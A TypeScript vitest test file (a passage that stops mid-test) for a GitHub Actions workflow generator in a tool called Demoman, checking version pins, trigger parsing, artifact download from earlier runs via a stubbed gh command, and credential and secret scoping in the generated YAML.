import { execFileSync, spawnSync } from "node:child_process";
import { randomUUID } from "node:crypto";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { type AppSpec, serializeApp } from "@demoman/run-core";
import { execGit, type Verified } from "@demoman/runner/package";
import { describe, expect, it } from "vitest";
import { parse, stringify } from "yaml";
import { type CiAsk, type CiIo, ciSetup } from "../src/ci-command.js";
import type { GithubFacts } from "../src/ci-github.js";
import { envFileValues, type NeededSecret } from "../src/ci-secrets.js";
import { type CiDeps, checkQuestion } from "../src/ci-setup.js";
import type { Watched } from "../src/ci-watch.js";
import {
  type CiOptions,
  expr,
  foundWorkflow,
  HANDOFF_SCRIPT,
  olderPinLine,
  ciWorkflow as workflow,
  workflowPin,
} from "../src/ci-workflow.js";

const ciWorkflow = (
  o: Omit<CiOptions, "app" | "secrets"> & Partial<CiOptions>,
): string => workflow({ app: null, secrets: { accounts: [], app: [] }, ...o });

// Most structure is asserted by the lines that carry it (every key sits at a
// fixed indent); `yaml`, a dev dependency, parses the variants where shape matters.
const push = ciWorkflow({ version: "0.2.0", trigger: "push", route: "pr" });
const deploy = ciWorkflow({
  version: "0.2.0",
  trigger: { deployment: "Production" },
  route: "pr",
});
const releaseY = ciWorkflow({
  version: "0.2.0",
  trigger: "release",
  route: "pr",
});
const dailyY = ciWorkflow({ version: "0.2.0", trigger: "daily", route: "pr" });
const triggers = [
  "push",
  "release",
  "daily",
  "manual",
  { deployment: "Production" },
] as const;
const app: AppSpec = {
  appVersion: 1,
  install: ["npm ci"],
  start: "npm start",
  url: "http://localhost:3000",
  timeoutSeconds: 60,
  env: {},
  secrets: ["STRIPE_KEY"],
  services: {
    postgres: {
      image: "postgres:16",
      ports: ["5432:5432"],
      env: { POSTGRES_PASSWORD: "dev" },
      options: "--health-cmd pg_isready",
    },
  },
};
const secrets = { accounts: ["SELLER"], app: ["STRIPE_KEY"] };
/** Every trigger, with and without an artifact, with and without app and secrets. */
const every = triggers.flatMap((trigger) =>
  [false, true].flatMap((artifact) =>
    [false, true].map((full) =>
      ciWorkflow({
        version: "0.2.0",
        trigger,
        route: "pr",
        ...(artifact ? { artifact } : {}),
        ...(full ? { app, secrets } : {}),
      }),
    ),
  ),
);
const withApp = ciWorkflow({
  version: "0.2.0",
  trigger: "push",
  route: "pr",
  app,
  secrets,
});
const lines = (y: string) => y.split("\n");
// The workflow as 0.9.8 wrote it, before the deliver job: `ciWorkflow` at
// d11babcf (push on trunk, route main, --artifact, ci-setup.test.ts's app)
// written to this file by a throwaway test, unedited.
const BEFORE_SPLIT = readFileSync(
  new URL("./workflow-before-split.yml", import.meta.url),
  "utf8",
);
const npx = (y: string) => lines(y).filter((l) => l.includes("npx --prefix"));

// What `refresh` and `status` say of the release CI records with. Red if an
// older pin goes unsaid, a same or newer one or an unreadable file is called
// older, or the checkout's copy is read instead of the default branch's.
describe("workflowPin", () => {
  const PATH = ".github/workflows/demoman.yml";
  const g = (cwd: string, ...a: string[]) =>
    execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", ...a], {
      cwd,
      encoding: "utf8",
    }).trim();
  /** A repo whose origin/main holds `onMain` (null: no workflow), its
   *  origin/HEAD naming it unless `noHead`. */
  const repoWith = (onMain: string | null, o: { noHead?: boolean } = {}) => {
    const root = mkdtempSync(join(tmpdir(), "pin-"));
    g(root, "init", "-q");
    if (onMain !== null) {
      mkdirSync(join(root, ".github/workflows"), { recursive: true });
      writeFileSync(join(root, PATH), onMain);
      g(root, "add", "-A");
    }
    g(root, "commit", "-q", "--allow-empty", "-m", "main");
    g(root, "remote", "add", "origin", "https://example.invalid/r.git");
    g(root, "update-ref", "refs/remotes/origin/main", "HEAD");
    if (o.noHead !== true)
      g(
        root,
        "symbolic-ref",
        "refs/remotes/origin/HEAD",
        "refs/remotes/origin/main",
      );
    return root;
  };
  const at = (version: string) =>
    workflow({
      version,
      trigger: "daily",
      route: "pr",
      app: null,
      secrets: { accounts: [], app: [] },
    });

  it("reads the default branch's copy, and says an older release, only an older one", async () => {
    const root = repoWith(at("0.9.7"));
    // The checkout is a branch whose copy is already updated: CI still runs main's.
    writeFileSync(join(root, PATH), at("0.9.9"));
    // Premise: the workflow names the release it was written by.
    expect(foundWorkflow(at("0.9.7"))).toMatchObject({ release: "0.9.7" });
    const older = await workflowPin(root, "0.9.9", execGit);
    expect(older).toEqual({
      file: PATH,
      ref: "origin/main",
      release: "0.9.7",
      older: true,
    });
    expect(olderPinLine(older, "0.9.9")).toBe(
      `${PATH} on origin/main (as last fetched) records with demoman@0.9.7, older than this demoman 0.9.9, and CI keeps that release until the workflow is updated: run npx demoman setup --ci, or Update CI in the Studio`,
    );
    for (const v of ["0.9.7", "0.9.6"]) {
      const pin = await workflowPin(root, v, execGit);
      expect(pin).toMatchObject({ older: false });
      expect(olderPinLine(pin, v)).toBeNull();
    }
  });

  it("tells no workflow from one it cannot read", async () => {
    // On main: none, though the checkout has one.
    const none = repoWith(null);
    mkdirSync(join(none, ".github/workflows"), { recursive: true });
    writeFileSync(join(none, PATH), at("0.9.7"));
    expect(await workflowPin(none, "0.9.9", execGit)).toEqual({ file: null });
    const notOurs = await workflowPin(
      repoWith("name: Other\n"),
      "0.9.9",
      execGit,
    );
    expect(notOurs).toMatchObject({ unreadable: expect.any(String) });
    expect(olderPinLine(notOurs, "0.9.9")).toBeNull();
    // No origin/HEAD: which branch CI runs is not known, and it says so.
    expect(
      await workflowPin(
        repoWith(at("0.9.7"), { noHead: true }),
        "0.9.9",
        execGit,
      ),
    ).toMatchObject({
      file: PATH,
      unreadable: expect.stringContaining("git remote set-head origin --auto"),
    });
    // No origin at all: no CI runs.
    const local = mkdtempSync(join(tmpdir(), "pin-"));
    g(local, "init", "-q");
    expect(await workflowPin(local, "0.9.9", execGit)).toEqual({ file: null });
  });
});

// An update keeps how the workflow on the default branch runs.
// Red if foundWorkflow misreads any trigger, route or artifact it writes.
describe("foundWorkflow", () => {
  const routes = (t: CiOptions["trigger"]) =>
    t === "release" || typeof t === "object"
      ? (["pr"] as const)
      : (["pr", "main"] as const);
  const cases = triggers.flatMap((trigger) =>
    routes(trigger).flatMap((route) =>
      [false, true].flatMap((artifact) =>
        [false, true].map((full) => ({ trigger, route, artifact, full })),
      ),
    ),
  );
  it("covers every trigger, both routes and the artifact", () => {
    // The premise: 5 triggers, 3 of them with route main, × artifact × app.
    expect(cases).toHaveLength((5 + 3) * 4);
  });
  it.each(cases)(
    "reads back $trigger $route artifact=$artifact app=$full",
    (c) => {
      const text = ciWorkflow({
        version: "0.9.8",
        trigger: c.trigger,
        route: c.route,
        ...(c.artifact ? { artifact: true } : {}),
        ...(c.full ? { app, secrets } : {}),
      });
      expect(foundWorkflow(text)).toEqual({
        trigger: c.trigger,
        route: c.route,
        artifact: c.artifact,
        release: "0.9.8",
      });
    },
  );
  // Red if the route is read only from `refresh --deliver`, or only from
  // `deliver`: setup's update path reads a workflow either release wrote.
  it("reads the route from a workflow written before the deliver job", () => {
    // Premise: the fixture is the old shape, delivering from refresh.
    expect(BEFORE_SPLIT).toContain(" refresh --deliver main ");
    expect(parse(BEFORE_SPLIT).jobs.deliver).toBeUndefined();
    expect(foundWorkflow(BEFORE_SPLIT)).toEqual({
      trigger: "push",
      route: "main",
      artifact: true,
      release: "0.9.8",
    });
    const now = ciWorkflow({
      version: "0.9.9",
      trigger: "push",
      route: "main",
    });
    // Premise: the new shape delivers only from its own job.
    expect(now).not.toContain("--deliver");
    expect(foundWorkflow(now)).toMatchObject({ route: "main" });
  });
  it("says why a workflow is not one it can read", () => {
    expect(foundWorkflow("name: Mine\non:\n  push:\njobs: {}\n")).toEqual({
      unreadable: "it has no refresh step that delivers by pr or main",
    });
    expect(
      foundWorkflow(
        "on:\n  pull_request:\njobs:\n  r:\n    run: npx demoman refresh --deliver pr\n",
      ),
    ).toEqual({ unreadable: "it runs on none of Demoman's triggers" });
  });
});

describe("ciWorkflow artifact", () => {
  const art = ciWorkflow({
    version: "0.2.0",
    trigger: "push",
    route: "pr",
    artifact: true,
  });
  it("artifact adds out-dir and the upload step, always unless guarded off", () => {
    const refresh = lines(art).find((l) => l.includes(" refresh --hand-off"));
    expect(refresh).toContain("--out-dir demoman-out");
    const at = lines(art).findIndex((l) =>
      l.includes("uses: actions/upload-artifact@v4"),
    );
    // Premise: the step exists and follows the refresh step.
    expect(at).toBeGreaterThan(lines(art).indexOf(refresh ?? ""));
    const step = lines(art).slice(at, at + 5);
    // Always, so a failed refresh still hands over what it made, but never
    // on Demoman's own commits, where the refresh step did not run.
    expect(step).toContain(
      `        if: ${expr("always() && steps.guard.outputs.skip != 'true'")}`,
    );
    expect(step).toContain("          name: demoman-videos");
    expect(step).toContain("          path: demoman-out");
  });
  it("artifact downloads the last artifact into demoman-out and compares against it there", () => {
    const refresh = lines(art).find((l) => l.includes(" refresh --hand-off"));
    expect(refresh).toContain("--previous demoman-out");
    const at = lines(art).indexOf("      - name: Fetch the last run's videos");
    // Premise: the step exists and comes before the refresh step.
    expect(at).toBeGreaterThan(0);
    expect(at).toBeLessThan(lines(art).indexOf(refresh ?? ""));
    const step = lines(art).slice(at, lines(art).indexOf(refresh ?? ""));
    expect(step).toContain(
      `        if: ${expr("steps.guard.outputs.skip != 'true'")}`,
    );
    expect(step).toContain(`          GH_TOKEN: ${expr("github.token")}`);
    expect(step).toContain("          EVENT: push");
    expect(step).toContain('          BRANCH: "main"');
    // gh reads another run's artifacts only with actions: read.
    expect(lines(art)).toContain("      actions: read");
  });

  /** The fetch step's script, as the workflow runs it. */
  const fetchScript = (y: string) => {
    const body = lines(y).slice(
      lines(y).indexOf("      - name: Fetch the last run's videos"),
    );
    const from = body.indexOf("        run: |") + 1;
    const end = body.findIndex(
      (l, i) => i >= from && !l.startsWith("          "),
    );
    return body
      .slice(from, end)
      .map((l) => l.slice(10))
      .join("\n");
  };
  const stepEnv = (y: string) => {
    const env: Record<string, string> = {};
    for (const k of ["EVENT", "BRANCH", "ENVIRONMENT"]) {
      const l = lines(y).find((x) => x.startsWith(`          ${k}: `)) ?? "";
      env[k] = l.slice(`          ${k}: `.length).replace(/^"|"$/g, "");
    }
    return env;
  };
  // A fake gh: `api` answers the fixture through the real jq the step passes
  // it (gh's --jq), and `run download` makes the folder, naming the run.
  const bin = mkdtempSync(join(tmpdir(), "gh-"));
  writeFileSync(
    join(bin, "gh"),
    `#!/bin/sh
echo "gh $*" >> "$LOG"
if [ "$1" = api ] && [ "$2" = -X ]; then
  [ "$DEPLIST" = fail ] && exit 1
  sha=$(printf '%s' "$*" | sed 's|.* sha=\\([0-9a-f]*\\) .*|\\1|')
  env=$(printf '%s' "$*" | sed 's|.* environment=\\([^ ]*\\) .*|\\1|')
  grep -cx "$env" "$DEPLOYS/$sha" 2>/dev/null || echo 0
  exit 0
fi
if [ "$1" = api ]; then
  case "$2" in
    */actions/workflows/*) [ "$LIST" = fail ] && exit 1; jq -r "$4" "$RUNS"; exit $? ;;
    */actions/runs/*) [ "$ARTLIST" = fail ] && exit 1
      id=$(printf '%s' "$2" | sed 's|.*/runs/\\([0-9]*\\)/.*|\\1|')
      if [ -f "$ARTS/$id.json" ]; then jq -r "$4" "$ARTS/$id.json"; else echo '{"artifacts":[]}' | jq -r "$4"; fi
      exit $? ;;
  esac
  exit 3
fi
mkdir -p demoman-out && echo "$3" > demoman-out/from
[ "$GET" = fail ] && exit 1
exit 0
`,
    { mode: 0o755 },
  );
  type Run = {
    id: number;
    created_at: string;
    event: string;
    head_branch: string;
    /** "HEAD" (the checkout's), "OFF" (a commit not on it), or a sha. */
    head_sha: string;
    path: string;
    head_repository: { id: number };
    repository: { id: number };
  };
  const run = (id: number, day: number, more: Partial<Run> = {}): Run => ({
    id,
    created_at: `2026-10-${String(day).padStart(2, "0")}T00:00:00Z`,
    event: "push",
    head_branch: "main",
    head_sha: "HEAD",
    path: ".github/workflows/demoman.yml",
    head_repository: { id: 1 },
    repository: { id: 1 },
    ...more,
  });
  const shell = (
    y: string,
    runs: Run[],
    artifacts: Record<number, "ok" | "expired">,
    env: Record<string, string> = {},
    /** Each sha's deployments, by environment name. */
    deployments: Record<string, string[]> = {},
  ) => {
    const cwd = mkdtempSync(join(tmpdir(), "ws-"));
    const git = (...a: string[]) =>
      execFileSync("git", a, { cwd, encoding: "utf8" }).trim();
    git("init", "-q");
    // The repo's own identity: CI's runner has none, and commit-tree needs one too.
    git("config", "user.name", "t");
    git("config", "user.email", "t@t");
    for (const m of ["one", "two"])
      git("commit", "-q", "--allow-empty", "-m", m);
    const shas: Record<string, string> = {
      HEAD: git("rev-parse", "HEAD"),
      // A commit off the checkout's history, as a tag named like the branch.
      OFF: git("commit-tree", git("rev-parse", "HEAD^{tree}"), "-m", "tag"),
    };
    const sha = (x: string) => shas[x] ?? x;
    const log = join(cwd, "log");
    writeFileSync(log, "");
    writeFileSync(
      join(cwd, "runs.json"),
      JSON.stringify({
        workflow_runs: runs.map((r) => ({ ...r, head_sha: sha(r.head_sha) })),
      }),
    );
    const deploys = join(cwd, "deploys");
    mkdirSync(deploys);
    for (const [k, envs] of Object.entries(deployments))
      writeFileSync(join(deploys, sha(k)), `${envs.join("\n")}\n`);
    const arts = join(cwd, "arts");
    mkdirSync(arts);
    for (const [id, state] of Object.entries(artifacts))
      writeFileSync(
        join(arts, `${id}.json`),
        JSON.stringify({
          artifacts: [{ name: "demoman-videos", expired: state === "expired" }],
        }),
      );
    const r = spawnSync("bash", ["-e", "-c", fetchScript(y)], {
      cwd,
      encoding: "utf8",
      env: {
        ...process.env,
        PATH: `${bin}:${process.env.PATH}`,
        GITHUB_REPOSITORY: "o/r",
        GITHUB_SERVER_URL: "https://github.com",
        GITHUB_WORKFLOW_REF:
          "o/r/.github/workflows/demoman.yml@refs/heads/main",
        LOG: log,
        RUNS: join(cwd, "runs.json"),
        ARTS: arts,
        DEPLOYS: deploys,
        ...stepEnv(y),
        ...env,
      },
    });
    const from = join(cwd, "demoman-out", "from");
    return {
      ...r,
      log: readFileSync(log, "utf8"),
      has: existsSync(join(cwd, "demoman-out")),
      head: shas.HEAD,
      from: existsSync(from) ? readFileSync(from, "utf8").trim() : null,
    };
  };
  it("premise: jq is here to run the step's selection, as gh's --jq would", () => {
    expect(spawnSync("jq", ["--version"]).status).toBe(0);
  });

  it("a push trigger takes this workflow's own newest push run on its branch with an artifact, never a fork's or another workflow's", () => {
    const runs = [
      run(400, 1),
      // Newer than ours, each with an artifact of the same name.
      run(900, 9, { event: "pull_request", head_repository: { id: 2 } }),
      run(850, 8, { head_repository: { id: 2 } }),
      run(800, 8, { path: ".github/workflows/other.yml" }),
      run(750, 7, { event: "deployment_status" }),
      run(700, 7, { head_branch: "feature" }),
      // A tag named "main": the branch filter matches it, its commit is off
      // the branch. Red: drop the merge-base check.
      run(650, 7, { head_sha: "OFF" }),
      // Ours: no artifact (a guard-skipped run), then an expired one.
      run(600, 6),
      run(550, 5),
      run(500, 4),
    ];
    const r = shell(art, runs, {
      400: "ok",
      900: "ok",
      850: "ok",
      800: "ok",
      750: "ok",
      700: "ok",
      650: "ok",
      550: "expired",
      500: "ok",
    });
    expect(r.status, r.stderr).toBe(0);
    // Red: drop the select — the fork's run 900 is the newest.
    expect(r.from, r.log).toBe("500");
    // Every event in one listing, so a manual run's artifact counts too
    // (review of #35, finding 3); the jq select keeps this trigger's own.
    expect(r.log).toContain(
      "gh api repos/o/r/actions/workflows/demoman.yml/runs?status=completed&per_page=100&branch=main",
    );
    expect(r.log).toContain(
      "gh run download 500 --repo o/r --name demoman-videos --dir demoman-out",
    );
  });

  // Review of #35, finding 3. Red when a manual run's artifact is never
  // the one the next run compares against.
  it("a manual run's artifact is the last run's when it is the newest", () => {
    const runs = [run(950, 10, { event: "workflow_dispatch" }), run(500, 4)];
    const r = shell(art, runs, { 950: "ok", 500: "ok" });
    expect(r.status, r.stderr).toBe(0);
    expect(r.from, r.log).toBe("950");
  });

  // Red when the manual trigger's step names no event or no
  // branch: the feature branch's manual run 900 is then the newest.
  it("a manual trigger takes this workflow's own newest manual run on its branch", () => {
    const man = ciWorkflow({
      version: "0.2.0",
      trigger: "manual",
      route: "pr",
      artifact: true,
    });
    expect(lines(man)).toContain("          EVENT: workflow_dispatch");
    expect(lines(man)).toContain('          BRANCH: "main"');
    const runs = [
      run(900, 9, { event: "workflow_dispatch", head_branch: "feature" }),
      run(800, 8, { event: "workflow_dispatch", head_repository: { id: 2 } }),
      run(500, 4, { event: "workflow_dispatch" }),
    ];
    const r = shell(man, runs, { 900: "ok", 800: "ok", 500: "ok" });
    expect(r.status, r.stderr).toBe(0);
    expect(r.from, r.log).toBe("500");
  });

  it("a deployment trigger takes this workflow's own newest deployment run with an artifact, on any branch", () => {
    const dep = ciWorkflow({
      version: "0.2.0",
      trigger: { deployment: "Production" },
      route: "pr",
      artifact: true,
    });
    expect(stepEnv(dep)).toEqual({
      EVENT: "deployment_status",
      BRANCH: "",
      ENVIRONMENT: "Production",
    });
    const d = { event: "deployment_status", head_branch: "v1.2" };
    const PREVIEW = "e".repeat(40);
    const r = shell(
      dep,
      [
        run(990, 9, { ...d, head_repository: { id: 2 } }),
        run(980, 8, { ...d, path: ".github/workflows/other.yml" }),
        run(970, 7),
        // A fork's preview deployment ran this workflow from this repo:
        // its commit was never deployed to Production. Red: drop the check.
        run(965, 7, { ...d, head_sha: PREVIEW }),
        run(960, 6, d),
      ],
      { 990: "ok", 980: "ok", 970: "ok", 965: "ok", 960: "ok" },
      {},
      { [PREVIEW]: ["Preview"], HEAD: ["Production"] },
    );
    expect(r.status, r.stderr).toBe(0);
    expect(r.from, r.log).toBe("960");
    // Premise: the preview run was asked about, and refused for its environment.
    expect(r.log).toContain(`sha=${PREVIEW} -f environment=Production`);
    expect(r.log).toContain(
      "gh api repos/o/r/actions/workflows/demoman.yml/runs?status=completed&per_page=100 ",
    );
  });

  it("the download step says why there is nothing to compare against, and never stops the job", () => {
    const ours = [run(500, 4)];
    const listFails = shell(art, ours, { 500: "ok" }, { LIST: "fail" });
    expect(listFails.status, listFails.stderr).toBe(0);
    expect(listFails.stdout).toContain(
      "::warning::This workflow's earlier runs could not be listed",
    );
    const artFails = shell(art, ours, { 500: "ok" }, { ARTLIST: "fail" });
    expect(artFails.status, artFails.stderr).toBe(0);
    expect(artFails.stdout).toContain(
      "::warning::Run 500's artifacts could not be listed",
    );
    expect(artFails.log).not.toContain("run download");
    const none = shell(art, ours, {});
    expect(none.status, none.stderr).toBe(0);
    expect(none.stdout).toContain(
      // The listing asks for per_page=100: the line counts what it read.
      "None of this workflow's newest 100 runs here has a demoman-videos artifact",
    );
    expect(none.log).not.toContain("run download");
    const getFails = shell(art, ours, { 500: "ok" }, { GET: "fail" });
    expect(getFails.status, getFails.stderr).toBe(0);
    expect(getFails.stdout).toContain(
      "::warning::Run 500's demoman-videos artifact could not be downloaded",
    );
    expect(getFails.has, "a half download is removed").toBe(false);
    const dep = ciWorkflow({
      version: "0.2.0",
      trigger: { deployment: "Production" },
      route: "pr",
      artifact: true,
    });
    const depOurs = [run(500, 4, { event: "deployment_status" })];
    const deployFails = shell(dep, depOurs, { 500: "ok" }, { DEPLIST: "fail" });
    expect(deployFails.status, deployFails.stderr).toBe(0);
    expect(deployFails.stdout).toContain(
      "::warning::The deployments of run 500's commit could not be listed",
    );
    expect(deployFails.log).not.toContain("run download");
    const got = shell(art, ours, { 500: "ok" });
    expect(got.status, got.stderr).toBe(0);
    // The baseline's run and commit, so a changed flow can be traced to it.
    expect(got.stdout).toBe(
      `Each files flow is compared with run 500's demoman-videos artifact, recorded at ${got.head}: https://github.com/o/r/actions/runs/500\n`,
    );
    expect(got.from).toBe("500");
  });
  it("without artifact, neither appears", () => {
    // The check job's own --out-dir is not the cumulative artifact's.
    expect(push.slice(0, push.indexOf("\n  check:\n"))).not.toContain(
      "--out-dir",
    );
    expect(push).not.toContain("--previous");
    expect(push.slice(0, push.indexOf("\n  check:\n"))).not.toContain(
      "name: demoman-videos",
    );
    expect(push).not.toContain("gh run download");
    expect(push).not.toContain("actions: read");
  });
  // Red when a failed flow's report and still are kept only with
  // --artifact, or the upload waits for a success that never comes.
  it("keeps a failed flow's report and still with or without the artifact", () => {
    for (const y of [push, art]) {
      const refresh = lines(y).find((l) => l.includes(" refresh --hand-off"));
      expect(refresh).toMatch(/ --failures demoman-failed$/);
      const at = lines(y).indexOf(
        "      - name: Keep what the failed flows showed",
      );
      // Premise: the step exists and follows the refresh step.
      expect(at).toBeGreaterThan(lines(y).indexOf(refresh ?? ""));
      const step = lines(y).slice(at, at + 7);
      expect(step).toEqual([
        "      - name: Keep what the failed flows showed",
        `        if: ${expr("failure() && steps.guard.outputs.skip != 'true'")}`,
        "        uses: actions/upload-artifact@v4",
        "        with:",
        "          name: demoman-failed",
        "          path: demoman-failed",
        "          if-no-files-found: ignore",
      ]);
    }
  });
});

describe("ciWorkflow", () => {
  it("pins the version in both npx lines", () => {
    // setup and refresh in each job that records, and deliver.
    expect(npx(push)).toHaveLength(5);
    for (const l of npx(push)) expect(l).toContain("demoman@0.2.0");
    expect(push).toContain("setup --browser-only");
    expect(push).not.toContain("setup --yes");
  });

  it("indents with spaces only and has the three top-level keys", () => {
    expect(push).not.toContain("\t");
    for (const key of ["name:", "on:", "jobs:"]) {
      expect(lines(push)).toContain(key === "name:" ? "name: Demoman" : key);
    }
    // Write permission is the refresh job's, never the workflow's.
    expect(lines(push)).not.toContain("permissions:");
    expect(push).toContain("      contents: write");
    expect(push).toContain("      pull-requests: write");
  });

  it("checks out the full history, for deliver's commit check", () => {
    expect(push).toContain("uses: actions/checkout@v4");
    expect(push).toContain("fetch-depth: 0");
  });

  it("checks out LFS files, so refresh compares videos and not pointers", () => {
    for (const y of [push, deploy]) {
      const checkout = y
        .split("uses: actions/checkout@v4\n")[1]
        ?.split("\n      - ")[0];
      expect(checkout).toContain("          lfs: true");
    }
  });

  it("no checkout leaves its token in .git/config, where the app's commands could read it", () => {
    for (const y of every) {
      const checkouts = y.split("uses: actions/checkout@v4\n").slice(1);
      // Premise: refresh's, deliver's and the check's.
      expect(checkouts).toHaveLength(3);
      for (const c of checkouts)
        expect(c.split("\n      - ")[0]).toContain(
          "          persist-credentials: false",
        );
    }
  });

  it("guards the push job against its own commits", () => {
    expect(push).toContain("[skip demoman]");
    expect(push).toContain("github.actor != 'github-actions[bot]'");
    expect(parse(push).jobs.refresh.if).toContain(
      "!contains(github.event.head_commit.message, '[skip demoman]')",
    );
  });

  // Red when the refresh can only wait for its trigger: push and
  // daily can be run by hand; release and deployment record a release or
  // a deployment, which a manual run does not have.
  it("push and daily can be run by hand; release and deployment cannot", () => {
    for (const y of [push, dailyY])
      expect(lines(y)).toContain("  workflow_dispatch:");
    for (const y of [releaseY, deploy])
      expect(lines(y)).not.toContain("  workflow_dispatch:");
    // A manual run records only the watched branch, never a feature branch:
    // the refresh job's first step refuses any other, and only
    // in the job a manual run starts.
    for (const y of [push, dailyY]) {
      expect(parse(y).jobs.refresh.steps[0]).toMatchObject({
        name: "A run by hand records main only",
        if: expr(
          "github.event_name == 'workflow_dispatch' && github.ref_name != 'main'",
        ),
      });
      expect(y.match(/A run by hand records/g)).toHaveLength(1);
    }
    for (const y of [releaseY, deploy])
      expect(y).not.toContain("A run by hand records");
  });

  // Review of #35, finding 4. Red when a manual run can skip itself: the
  // push guard or daily's "nothing new" check answer for automatic runs.
  it("a manual run always refreshes: no guard or freshness check skips it", () => {
    const manual = expr("github.event_name != 'workflow_dispatch'");
    expect(push).toMatch(
      new RegExp(
        `name: Skip Demoman's own commits\\n {8}id: guard\\n {8}if: ${manual.replace(/[$()|{}.]/g, "\\$&")}`,
      ),
    );
    expect(dailyY).toMatch(
      new RegExp(
        `name: Anything new since the last refresh\\?\\n {8}id: fresh\\n {8}if: ${manual.replace(/[$()|{}.]/g, "\\$&")}`,
      ),
    );
    // A successful manual run is a point to measure "new" from, as a
    // scheduled one is.
    expect(dailyY).toContain(
      '(.event == "schedule" or .event == "workflow_dispatch")',
    );
  });

  it("has no start step in any trigger", () => {
    for (const y of [push, deploy, releaseY, dailyY]) {
      expect(y).not.toMatch(/Start your app/);
      expect(y).not.toContain("wait-on");
    }
  });

  it("triggers on deployment_status and refreshes the deployed URL", () => {
    expect(lines(deploy)).toContain("  deployment_status:");
    expect(deploy).toContain(
      "github.event.deployment_status.state == 'success'",
    );
    expect(deploy).toContain(
      "github.event.deployment.environment == 'Production'",
    );
    // The URL reaches the shell through env, never interpolated into it.
    expect(deploy).toContain('--base-url "${DEMOMAN_BASE_URL:?');
    expect(deploy).toContain(
      `DEMOMAN_BASE_URL: ${expr("github.event.deployment_status.environment_url")}`,
    );
    expect(deploy).toContain(`ref: ${expr("github.event.deployment.sha")}`);
    expect(push).not.toContain("--base-url");
  });

  it("gives Vercel's bypass secret to the refresh steps only, never to deliver", () => {
    const SECRET = "VERCEL_AUTOMATION_BYPASS_SECRET";
    type Step = { name?: string; env?: Record<string, string> };
    const jobs = parse(deploy).jobs as Record<string, { steps: Step[] }>;
    const refreshEnv = (job: string) =>
      jobs[job]?.steps.find((s) => s.name === "Refresh the repo's flows")?.env;
    for (const job of ["refresh", "check"]) {
      expect(refreshEnv(job)?.[SECRET], job).toBe(expr(`secrets.${SECRET}`));
      // Beside the URL it may be sent to, and in no other step.
      expect(refreshEnv(job)?.DEMOMAN_BASE_URL, job).toBeDefined();
      expect(
        jobs[job]?.steps.filter((s) => JSON.stringify(s).includes(SECRET)),
        job,
      ).toHaveLength(1);
    }
    expect(
      Object.keys(jobs),
      "premise: deliver is a job of this workflow",
    ).toContain("deliver");
    expect(JSON.stringify(jobs.deliver)).not.toContain(SECRET);
    // Only a deployment is recorded at an origin it could go to.
    for (const y of [push, releaseY, dailyY]) expect(y).not.toContain(SECRET);
  });

  it("says the deployment named no URL, rather than misusing --base-url", () => {
    const line = npx(deploy).find((l) => l.includes(" refresh "));
    const run = line?.trim().replace(/^run: /, "") ?? "";
    expect(run, "premise: the refresh run line").toContain(
      "refresh --hand-off",
    );
    const bin = mkdtempSync(join(tmpdir(), "npx-"));
    writeFileSync(join(bin, "npx"), '#!/bin/sh\necho "npx $*"\n', {
      mode: 0o755,
    });
    const shell = (url: string) =>
      spawnSync("bash", ["-e", "-c", run], {
        encoding: "utf8",
        env: {
          ...process.env,
          PATH: `${bin}:${process.env.PATH}`,
          DEMOMAN_BASE_URL: url,
        },
      });
    const empty = shell("");
    expect(empty.status).not.toBe(0);
    expect(empty.stdout, "npx must not run").toBe("");
    expect(empty.stderr).toContain("named no environment_url");
    const set = shell("https://app.example.com");
    expect(set.status, set.stderr).toBe(0);
    expect(set.stdout).toContain("--base-url https://app.example.com");
  });

  it("interpolates no expression into any run line, in either shape", () => {
    for (const y of [push, deploy, withApp]) {
      const runs = lines(y).filter((l) => l.trim().startsWith("run:"));
      expect(
        runs.length,
        "premise: the workflow has run lines",
      ).toBeGreaterThan(3);
      for (const l of runs) expect(l, l).not.toContain("${{");
    }
  });

  it("passes the route to deliver", () => {
    expect(push).toContain(" deliver pr demoman-handoff\n");
    expect(deploy).toContain(" deliver pr demoman-handoff\n");
    expect(
      ciWorkflow({ version: "0.2.0", trigger: "push", route: "main" }),
    ).toContain(" deliver main demoman-handoff\n");
  });

  it("installs exactly the named fonts", () => {
    const apt = lines(push).find((l) => l.includes("apt-get install"));
    expect(apt).toContain("fonts-noto-core fonts-noto-color-emoji");
    expect(apt?.trim().endsWith("fonts-noto-color-emoji")).toBe(true);
  });

  it("caches Playwright's browsers keyed on the version", () => {
    expect(push).toContain("path: ~/.cache/ms-playwright");
    expect(push).toContain("key: playwright-0.2.0");
  });

  it("refuses an environment name that would break the quoting", () => {
    expect(() =>
      ciWorkflow({
        version: "0.2.0",
        trigger: { deployment: "a'b" },
        route: "pr",
      }),
    ).toThrow(/environment/);
  });
});

/** The condition a step after the guard runs on. Only the failure upload
 *  waits for a failure, and the hand-off runs unless cancelled, each never
 *  past the guard; the hand-off's upload and the ready that follows it run
 *  only on the hand-off's own output. Every other step runs on the guard. */
const ifOf = (step: string): string => {
  const guard = "steps.guard.outputs.skip != 'true'";
  if (step.startsWith("      - name: Keep what the failed flows showed"))
    return `if: ${expr(`failure() && ${guard}`)}`;
  if (step.startsWith("      - name: Hand off to the deliver job"))
    return `if: ${expr(`!cancelled() && ${guard}`)}`;
  if (step.includes("        id: upload\n"))
    return `if: ${expr("!cancelled() && steps.handoff.outputs.present == 'true'")}`;
  if (step.startsWith("      - name: Ready for the deliver job"))
    return `if: ${expr("!cancelled() && steps.upload.outcome == 'success'")}`;
  return `if: ${expr(guard)}`;
};

describe("the loop guard", () => {
  /** The steps of the job, each as its own block of lines. */
  const steps = (y: string) =>
    y
      .slice(y.indexOf("    steps:\n") + 11, y.indexOf("\n  deliver:\n"))
      .split(/\n(?= {6}- )/)
      .filter((b) => b.startsWith("      - "));

  for (const [name, y, sha] of [
    ["push", push, "github.sha"],
    ["deployment", deploy, "github.event.deployment.sha"],
  ] as const) {
    it(`${name}: a guard step follows the checkout and every later step is conditioned on it`, () => {
      // A push run by hand is refused off its branch before the checkout;
      // it comes before the guard, so the guard cannot skip it.
      const byHand = steps(y).filter((b) => b.includes("A run by hand"));
      expect(byHand).toHaveLength(name === "push" ? 1 : 0);
      if (name === "push") expect(steps(y)[0]).toBe(byHand[0]);
      const all = steps(y).filter((b) => !b.includes("A run by hand"));
      expect(all.length).toBeGreaterThan(4);
      expect(all[0]).toContain("actions/checkout@v4");
      expect(all[1]).toContain("id: guard");
